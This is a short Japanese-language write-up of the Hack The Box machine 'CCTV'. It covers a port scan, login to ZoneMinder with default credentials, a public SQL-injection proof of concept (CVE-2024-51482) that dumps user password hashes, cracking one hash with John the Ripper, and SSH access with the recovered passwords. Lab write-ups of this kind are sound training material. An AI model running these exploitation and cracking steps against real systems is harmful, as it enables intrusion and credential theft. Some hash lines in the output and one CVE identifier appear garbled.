# Machine - CCTV
　　
## port scan

```text
#script無し、全探索
┌──(kali㉿kali)-[~/htb/cctv]
└─$ nmap  -Pn -p- --min-rate 5000 -oN nmapAll.txt cctv.htb                                                    
Starting Nmap 7.98 ( https://nmap.org ) at 2026-05-03 01:43 -0400
Warning: 10.129.244.156 giving up on port because retransmission cap hit (10).
Nmap scan report for cctv.htb (10.129.244.156)
Host is up (0.28s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

## Access

### HTTPに繋いでみる。

ZoneMinderというサービスが動いていた。

admin/adminでログインできた。

ZoneMinder v1.37.63はCVE-2026-27470というSQLi脆弱性があるようだ。
CVE-2024-51482もあった。

https://github.com/plur1bu5/CVE-2024-51482-PoC

~~~bash
┌──(kali㉿kali)-[~/htb/cctv/CVE-2024-51482-PoC]
└─$ python3 poc.py -t http://cctv.htb/zm -u admin -p admin --delay 3 --threads 5
[*] Target: http://cctv.htb/zm
[*] Delay: 3s | Threads: 5
[+] Authenticated as admin
[*] Testing vulnerability...
[+] Target is VULNERABLE!

[*] Default mode: Dumping zm.Users credentials...
[*] Dumping data from 'zm.Users'...
[+] Extracted: adminars | Current: admin
[+] Extracted: $2y$10$cmytVWFRnt1XfqsItsJRVe/ApxWxcIFQcURnm5N.rhlULwM0jrtbmQcURnm5N.rhlULwM0jrtbm
[+] Extracted: markhars | Current: mark
[+] Extracted: $2y$10$prZGnazejKcuTv5bKNexXOgLyQaok0hq07LW7AJ/QNqZolbXKfFG.q07LW7AJ/QNqZolbXKfFG.
[+] Extracted: superadmin | Current: superadmin
[+] Extracted: $2y$10$t5z8uIT.n9uCdHCNidcLf.39T1Ui9nrlCkdXrzJMnJgkTiAvRUM6mlCkdXrzJMnJgkTiAvRUM6m

=============================================================================
| Username   | Password                                                     |
=============================================================================
| admin      | $2y$10$cmytVWFRnt1XfqsItsJRVe/ApxWxcIFQcURnm5N.rhlULwM0jrtbm |
| mark       | $2y$10$prZGnazejKcuTv5bKNexXOgLyQaok0hq07LW7AJ/QNqZolbXKfFG. |
| superadmin | $2y$10$t5z8uIT.n9uCdHCNidcLf.39T1Ui9nrlCkdXrzJMnJgkTiAvRUM6m |
=============================================================================
~~~

markのパスワードハッシュを求める。

~~~bash
┌──(kali㉿kali)-[~/htb/cctv/CVE-2024-51482-PoC]
└─$ cat hash.txt    
$2y$10$prZGnazejKcuTv5bKNexXOgLyQaok0hq07LW7AJ/QNqZolbXKfFG.

┌──(kali㉿kali)-[~/htb/cctv/CVE-2024-51482-PoC]
└─$ john ./hash.txt --wordlist=~/SecLists/Passwords/Leaked-Databases/rockyou.txt  --format=bcrypt
Using default input encoding: UTF-8
Loaded 1 password hash (bcrypt [Blowfish 32/64 X3])
Cost 1 (iteration count) is 1024 for all loaded hashes
Will run 8 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
opensesame       (?)     
1g 0:00:00:21 DONE (2026-05-03 06:46) 0.04629g/s 276.6p/s 276.6c/s 276.6C/s mangos..teamo123
Use the "--show" option to display all of the cracked passwords reliably
Session completed. 
~~~

下記でSSHでアクセスでき、CVE-2026023744を使って、user.txt, root.txtを取得できた。
~~~text
ID: mark
PW: opensesame
~~~
~~~text
ID: superadmin
PW: admin
~~~
